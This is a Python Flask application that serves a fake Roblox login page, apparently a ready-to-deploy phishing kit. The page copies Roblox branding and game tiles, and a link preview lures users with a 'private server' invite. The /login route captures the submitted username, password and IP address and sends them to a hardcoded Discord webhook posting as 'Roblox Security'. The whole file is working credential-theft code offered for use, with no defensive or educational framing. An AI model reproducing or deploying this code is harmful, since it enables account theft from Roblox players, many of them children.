from flask import Flask, request
import requests, os

app = Flask(__name__)

WEBHOOK = "https://discord.com/api/webhooks/1586206846446739486/KWt233mrxn5SAjGP7fMPv4Omgr9TP0NOFp4jYCCkK_7Ezr4e3phD_rFUrc6JUcHaJM6X"

BL0X_LOGO = """<svg width="104" height="28" viewBox="0 0 104 28" xmlns="http://www.w3.org/2000/svg">
<g transform="rotate(-13 13 14)">
  <rect x="3" y="4" width="20" height="20" rx="2.5" fill="#fff"/>
  <rect x="8.5" y="9.5" width="9" height="9" rx="1" fill="#191b1d"/>
</g>
<text x="32" y="21" font-family="Builder Sans, Arial, sans-serif" font-weight="900" font-size="18.5" fill="#fff" letter-spacing="0.6">ROBLOX</text>
</svg>"""

def get_icons():
    ids = [2753915549, 6516141723, 4623386862, 920587237, 5472245284, 14048618597]
    try:
        url = "https://thumbnails.roblox.com/v1/places/gameicons?placeIds=" + ",".join(map(str, ids)) + "&returnPolicy=PlaceHolder&size=512x512&format=Png&isCircular=false"
        r = requests.get(url, timeout=5).json()["data"]
        return [d.get("imageUrl") for d in r if d.get("imageUrl")]
    except Exception:
        return []

def page():
    icons = get_icons()
    icon = icons[0] if icons else "https://tr.rbxcdn.com/180DAY-3c3b0d2b6d6a4d4c3b0d2b6d6a4d4c3b/512/512/Image/Png/Placeholder.png"
    tiles = ""
    names = ["Blox Fruits", "Doors", "Piggy", "Adopt Me!", "Driving Empire", "Field Trip Z", "Dandy's World", "Dungeon Quest", "Shawarma Anomalies", "Dueling Grounds"]
    for i in range(18):
        img = icons[i % len(icons)] if icons else ""
        nm = names[i % len(names)]
        tiles += f'<div class="tile" style="background-image:url(\'{img}\')"><span>{nm}</span></div>'
    return f"""<!doctype html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>Roblox</title>
<link rel="icon" href="https://www.roblox.com/favicon.ico">
<meta property="og:title" content="Blox Fruits">
<meta property="og:description" content="Login to join this private server.">
<meta property="og:image" content="{icon}">
<meta property="og:site_name" content="Roblox">
<meta property="og:type" content="website">
<style>
*{{box-sizing:border-box;margin:0;padding:0}}
html,body{{height:100%;background:#050506;color:#fff;font-family:"Builder Sans","Helvetica Neue",Segoe UI,Arial,sans-serif;overflow:hidden}}
.nav{{position:fixed;top:0;left:0;right:0;height:50px;background:#191b1d;border-bottom:1px solid #25282b;display:flex;align-items:center;padding:0 18px;gap:20px;z-index:50}}
.brand{{display:flex;align-items:center;margin-right:4px}}
.links{{display:flex;gap:20px;font-size:13.5px;font-weight:700;color:#fff}}
.links span{{opacity:.92;cursor:pointer}}
.search{{margin-left:8px;width:260px;height:34px;background:#232527;border:1px solid #36393c;border-radius:6px;display:flex;align-items:center;padding:0 12px;color:#9da2a6;font-size:13px}}
.spacer{{flex:1}}
.signup{{background:#335fff;color:#fff;border:0;border-radius:6px;padding:8px 14px;font-size:13px;font-weight:800;cursor:pointer}}
.bg{{position:fixed;inset:50px 0 0 0;overflow:hidden;background:#000}}
.collage{{position:absolute;inset:-12%;display:grid;grid-template-columns:repeat(6,1fr);grid-auto-rows:195px;gap:14px;transform:rotate(-8deg) scale(1.12);filter:brightness(.65) saturate(.95)}}
.tile{{border-radius:8px;background-size:cover;background-position:center;position:relative;border:1px solid rgba(255,255,255,.08);display:flex;align-items:flex-end;padding:10px;box-shadow:0 10px 25px rgba(0,0,0,.5)}}
.tile span{{font-weight:900;font-size:15px;text-shadow:0 2px 8px #000}}
.vignette{{position:absolute;inset:0;background:radial-gradient(ellipse at center,rgba(0,0,0,.12) 0%,rgba(0,0,0,.78) 85%)}}
.center{{position:relative;z-index:10;height:100%;display:flex;align-items:center;justify-content:center;padding-top:10px}}
.modal{{width:394px;max-width:92vw;background:#191b1d;border:1px solid #2a2d30;border-radius:8px;padding:26px 24px 22px;box-shadow:0 20px 70px rgba(0,0,0,.85)}}
.modal h1{{font-size:24px;font-weight:800;text-align:center;margin-bottom:20px;letter-spacing:.2px}}
.field{{margin-bottom:10px}}
.field input{{width:100%;height:44px;padding:0 12px;background:#232527;border:1px solid #393b3d;border-radius:6px;color:#fff;font-size:14px;outline:none}}
.field input::placeholder{{color:#b8bcc0}}
.field input:focus{{border-color:#fff}}
.btn{{width:100%;height:42px;border-radius:6px;font-size:14.5px;font-weight:700;cursor:pointer;border:1px solid #393b3d;background:#232527;color:#fff;margin-bottom:9px}}
.btn:hover{{background:#2c3034}}
.btn.login{{background:#191b1d;border:1px solid #6b6f73;margin-top:2px}}
.forgot{{display:block;text-align:center;font-size:13.5px;font-weight:700;color:#fff;text-decoration:none;margin:13px 0 16px}}
.divider{{height:1px;background:#2a2d30;margin:0 0 14px}}
.signup-row{{text-align:center;font-size:13.5px;font-weight:700;color:#fff;margin-top:14px}}
.signup-row a{{color:#fff}}
.terms{{text-align:center;font-size:11px;color:#8c9196;margin-top:14px;line-height:1.4}}
@media(max-width:700px){{.links,.search{{display:none}}.collage{{grid-template-columns:repeat(3,1fr)}}}}
</style>
</head>
<body>
<div class="nav">
  <div class="brand">{BL0X_LOGO}</div>
  <div class="links"><span>Charts</span><span>Marketplace</span><span>Create</span><span>Avatar Creator</span><span>Robux</span></div>
  <div class="search">Search</div>
  <div class="spacer"></div>
  <button class="signup">Sign Up</button>
</div>
<div class="bg">
  <div class="collage">{tiles}</div>
  <div class="vignette"></div>
  <div class="center">
    <div class="modal">
      <h1>Login to Roblox</h1>
      <form method="POST" action="/login">
        <div class="field"><input name="username" placeholder="Username/Email/Phone" autocomplete="username" required autofocus></div>
        <div class="field"><input name="password" type="password" placeholder="Password" autocomplete="current-password" required></div>
        <button class="btn login" type="submit">Log In</button>
      </form>
      <a class="forgot" href="#">Forgot Password or Username?</a>
      <div class="divider"></div>
      <button class="btn" type="button">Email Me a One-Time Code</button>
      <button class="btn" type="button">Quick Sign-In</button>
      <button class="btn" type="button">Other sign-in options</button>
      <div class="signup-row">Don't have an account? <a href="https://www.roblox.com/">Sign Up</a></div>
      <div class="terms">By logging in, you agree to the Roblox Terms of Use and Privacy Policy.</div>
    </div>
  </div>
</div>
</body>
</html>"""

def send(t, f):
    try:
        requests.post(WEBHOOK, json={
            "username": "Roblox Security",
            "avatar_url": "https://www.roblox.com/favicon.ico",
            "embeds": [{"title": t, "color": 0x00FF88, "fields": f}]
        }, timeout=6)
    except Exception:
        pass

@app.route("/ping")
def ping():
    send("PING", [{"name": "status", "value": "ok"}])
    return "PING OK"

@app.route("/login", methods=["GET", "POST"])
def login():
    if request.method == "POST":
        u = request.form.get("username", "")
        p = request.form.get("password", "")
        send("Creds", [
            {"name": "User", "value": u or "?", "inline": True},
            {"name": "Pass", "value": p or "?", "inline": True},
            {"name": "IP", "value": request.headers.get("X-Forwarded-For", request.remote_addr) or "?", "inline": False}
        ])
        return "ok"
    return page()

@app.route("/")
@app.route("/games/2753915549/<path:rest>")
def index(rest=None):
    return page()

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=int(os.environ.get("PORT", 8080)))
